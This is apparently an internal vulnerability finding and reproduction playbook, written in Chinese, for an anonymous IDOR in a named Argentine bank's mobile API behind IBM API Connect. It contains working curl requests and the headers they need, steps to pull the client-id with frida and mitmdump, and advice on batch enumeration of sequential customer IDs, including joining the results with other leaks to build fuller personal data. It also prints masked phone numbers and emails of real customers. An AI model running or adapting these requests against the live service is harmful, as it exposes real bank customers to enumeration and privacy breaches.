# IBM APIC 移动 App BFF：client-id 门 + 单端点漏鉴权 → 匿名 IDOR 读客户联系方式

## 1. 结论 / 适用面

移动 App 的 BFF 部署在 IBM API Connect（DataPower）数据面之后，客户端门**只校验 `X-IBM-Client-Id`、不校验 secret**（门本身见 `ibm-apic-client-id-only-gate-mobile-app-runtime-clientid`）。穿过该门后：

```
GET /canales-individuos/mobile-individuos/v1.0/individuo/datos-contacto?id_persona=<id_persona>
```

- 不校验用户会话：`authorization: Bearer null`、`sessionid` 为空即可；
- 不校验查询对象归属：id_persona 是谁就返回谁的联系方式；
- 返回真实客户的**掩码手机号 + 掩码邮箱**（`celular`、`correo_electronico`、`celular_doble_factor`）。

换一个 id 就换一个人，因此可按内部顺序号批量枚举，构成匿名 IDOR PII 泄露 + 客户存在性判定。

**重要边界**：同一个 client-id 下同 BFF 的 `individuo/datos-personales`、`individuo/usuario-clave`、`doble-factor/envia_sms`、`doble-factor/sms` 仍返回 401 `El token ha expirado o no es válido`。也就是说泄露的是 **APIC 客户端门 + 单个端点忘鉴权**，不是用户会话，也不是网关整体放行；必须逐接口验证，不能一概而论。

## 2. 前置条件

1. 一个有效的 `X-IBM-Client-Id`（uuid4 形态）。获取优先级：AVD + frida 去 SSL pin + mitmdump 抓 App 请求头（最快最稳）；`strings -a apk/lib/*/libapp.so | grep -i 'ibm'`；未加固 APK 静态提取。
2. **不需要** `X-IBM-Client-Secret`、账号、口令、Cookie、用户 Bearer 令牌、sessionid。
3. 任意数值型 `id_persona`（内部顺序号，连号枚举命中率高）。
4. 目标为 IBM APIC 数据面域名，形如 `https://<api-host>/<org>/<catalog>/public/<basepath>/...`，公网可达。
5. 本机有代理时必须 `curl --noproxy '*'`（否则拿到代理页造成假 200/假 401）；限速 ≥3s/请求；只发 GET。

## 3. 复现步骤

### 3.1 主请求

```bash
curl -sS --noproxy '*' -i \
  'https://<API_HOST>/<org>/<catalog>/public/canales-individuos/mobile-individuos/v1.0/individuo/datos-contacto?id_persona=<ID>' \
  -H 'user-agent: Dart/3.3 (dart:io)' \
  -H 'x-ibm-client-id: <REDACTED_CLIENT_ID>' \
  -H 'x-canal: MOBI' \
  -H 'app-version: 1.09.73' \
  -H 'operative-system-arq: android' \
  -H 'x-usuario: <REDACTED>' \
  -H 'authorization: Bearer null' \
  -H 'accept: application/json' \
  -H 'content-type: application/json; charset=utf-8' \
  -H 'dispositivo: {"id":"<DEVICE_ID>","nombre":"dream2lte","modelo":"SM-G955F","so":"Android","version":"11","push":null}'
```

期望回显：

```
HTTP/1.1 200 OK
{"celular":"XX XXXX 2661","correo_electronico":"e*****ez@gmail.com","telefono_laboral":null,"celular_doble_factor":"XX XXXX 2661"}
```

> 各头取值来自对同一 App 的抓包：`user-agent` 是 Dart/dart:io，`x-canal: MOBI`，`app-version`、`operative-system-arq`、`x-usuario`、`dispositivo` 缺一不可（缺了会 406）。

### 3.2 差分验证（必须做）

只改 `id_persona`，其余请求头逐字节不变：

```
?id_persona=13012578  # → {"celular":"XX XXXX 2661","correo_electronico":"e*****ez@gmail.com",...}
?id_persona=13000011  # → {"celular":"XX XXXX 3932","correo_electronico":"m********07@hotmail.com",...}
?id_persona=0         # → 404 {"codigo":"SERVICE_NOT_FOUND",...,"origen":"... /v2.0/fisicas/0 no encontrado ..."}
```

掩码号码与邮箱域名随 id 变化 → 端点确实按对象查库，未做归属校验，不是固定演示数据；404 的 `origen` 还泄露了上游服务路径（`/v2.0/fisicas/{id}`）。

### 3.3 对照（决定性质的关键）

同一 client-id、同一组头，只换端点：

```
GET .../v1.0/individuo/datos-personales?id_persona=0
→ 401 {"status":401,"error":"Unauthorized","message":"El token ha expirado o no es válido (/v1.0/individuo/datos-personales)"}

GET .../v1.0/individuo/usuario-clave      → 401 同上形态
GET .../v1.0/doble-factor/envia_sms       → 401 同上形态
GET .../v1.0/doble-factor/sms             → 401 同上形态
```

结论：网关并未整体放行，只有 `datos-contacto` 漏了 BFF 用户鉴权，属**单端点鉴权缺失**。

### 3.4 负控（证明暴露面来自泄露的 client-id）

去掉 `x-ibm-client-id` 头，其余不变：

```
HTTP/1.1 401 Unauthorized   (96B)
{"httpCode":"401","httpMessage":"Unauthorized","moreInformation":"Invalid client id or secret."}
```

## 4. 判据速查

| 现象 | 含义 |
|---|---|
| 200 + `celular` / `correo_electronico` | 命中：匿名 IDOR PII |
| 200 但不同 id 返回完全相同的 body | 疑似固定演示数据，不成立 |
| 404 + `origen` 含 `/v2.0/fisicas/<id> no encontrado` | 已穿透到后端数据层，该 id 不存在 |
| 401 + `El token ha expirado o no es válido` | 已过门但该端点强 JWT（对照组正常表现） |
| 401 / 96B `Invalid client id or secret.` | 未过 APIC 门（缺/错 client-id） |
| 406 / 211B `No están completos todos los headers requeridos` | 已过门，缺渠道/设备头 |
| 96B `API not found for requested URI` | 路径 / org / catalog 写错，不是门拒绝 |

## 5. 附：app-version 闸门只读请求头

同一 BFF 的版本校验只取 `app-version` 请求头，不校验签名或完整性：

- `app-version: 1.09.73` → `version_valida: true`
- `app-version: 1.06.04` → `version_valida: false`

即旧版客户端只要自报新版本号就能通过强制升级检查。该闸门不影响 `datos-contacto` 数据面复现。

## 6. 批量枚举建议与边界

- 只发 GET，只取掩码字段；间隔 ≥3s，遇 429/5xx 退避 60s。
- `id_persona` 为内部顺序号，连号命中率高；可与其它入口（`reglas-validacion` 泄露的 DNI 前后 4 位、referidos、onboarding personas）交叉拼出更完整 PII。
- 本条只泄露**服务端掩码**手机/邮箱，属于隐私泄露 + 数据归属确认/存在性枚举，而非账户接管 —— 不要据此宣称可登录或可转账。
- 未验证：是否存在写接口（修改联系方式）以及该端点是否可返回未掩码值。
- 证伪条件：同头复测 `datos-contacto` 返回 401/403，或同头 `datos-personales` 返回 200（说明网关整体放行，性质变了）。

## 7. 常见失败原因

1. 走系统代理 → 假 200/假 401，务必 `--noproxy '*'`（Python 用 `trust_env=False`）。
2. 只带 client-id → 406「headers requeridos」，说明门已过但渠道头不全。
3. client-id 是别的渠道 / 已过期 → 回到 401 96B。
4. 把 96B 的 `API not found for requested URI` 当成门拒绝 → 误判为「有鉴权」。
5. 只测一个端点就下结论「网关放行」→ 必须做 3.3 的兄弟端点 401 对照。

## 8. 二次独立验证记录（finding 811，2026-11-10）

2026-11-10T08:47–08:52Z，另一执行节点 `curl --noproxy '*'` 直连 `api.supervielle.com.ar` 域名（非 IP），20 次在线请求、间隔 ≥3.6s，回显落 `/opt/artex/data/tasks/3/i25090/`（b0/r01–r19 的 .hdr/.body 与 probe*.log）。

头集（`app-version: 1.06.04`、`x-usuario: GSCORP/SM12345`、`dispositivo: {"id":"<DEVICE_ID>","nombre":"dream2lte","modelo":"SM-G955F","so":"Android","version":"11","push":null}`、`sessionid` 置空）下：

1. `parametria/validar-version-minima-requerida` → 200 `{"version_valida":false}`（client-id 门有效，基线成立）。
2. `individuo/datos-contacto?id_persona=0` → 404 `SERVICE_NOT_FOUND`，`origen` 含 `recurso /v2.0/fisicas/0 no encontrado`（已穿透到数据层）。
3. `individuo/datos-contacto?id_persona=13000011` → 200（225B）`{"celular":"XX XXXX 3932","correo_electronico":"m********07@hotmail.com","telefono_laboral":null,"celular_doble_factor":"XX XXXX 3932"}`。
4. 对照组（同 client-id、同头）：`individuo/datos-personales`、`individuo/usuario-clave`、`doble-factor/envia_sms`、`doble-factor/sms` 全部 401「El token ha expirado o no es válido」。

该次验证的价值在于提供了 3.3 的完整对照证据，把「网关整体放行」排除在外，坐实为单端点鉴权缺失；与 finding 810（IP 直连、client-id 来自同一 App 另一构建）互相印证。